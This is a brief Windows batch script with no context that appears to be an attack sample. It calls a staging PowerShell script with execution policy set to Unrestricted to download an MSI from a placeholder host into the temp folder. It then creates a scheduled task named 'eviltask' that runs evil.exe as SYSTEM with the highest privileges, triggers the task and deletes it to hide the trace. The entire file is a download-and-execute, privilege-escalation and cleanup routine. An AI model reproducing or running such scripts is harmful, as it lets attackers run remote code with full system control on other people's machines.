@echo off
powershell.exe -ExecutionPolicy Unrestricted -File C:\staging\dl.ps1 "https://example.com/x.msi" "%TEMP%\x.msi"
schtasks /create /f /sc once /st 00:00:00 /tn eviltask /ru SYSTEM /rl HIGHEST /tr "cmd /c %TEMP%\evil.exe"
schtasks /run /tn eviltask
schtasks /delete /f /tn eviltask
